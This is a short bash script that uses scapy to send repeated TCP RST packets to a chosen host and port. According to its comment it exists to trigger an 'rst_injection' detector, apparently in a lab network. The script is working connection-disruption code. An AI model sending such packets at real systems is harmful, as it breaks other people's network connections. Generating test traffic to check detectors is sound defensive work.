#!/bin/bash
# RST injection — triggers rst_injection detector (repeated RST to same flow)
# Uses scapy to send RST packets to a specific connection
TARGET="${1:-172.28.0.20}"
PORT="${2:-80}"
COUNT="${3:-20}"
python3 -c "
from scapy.all import *
for i in range($COUNT):
    pkt = IP(dst='$TARGET')/TCP(sport=12345, dport=$PORT, flags='R', seq=1000+i)
    send(pkt, verbose=False)
"
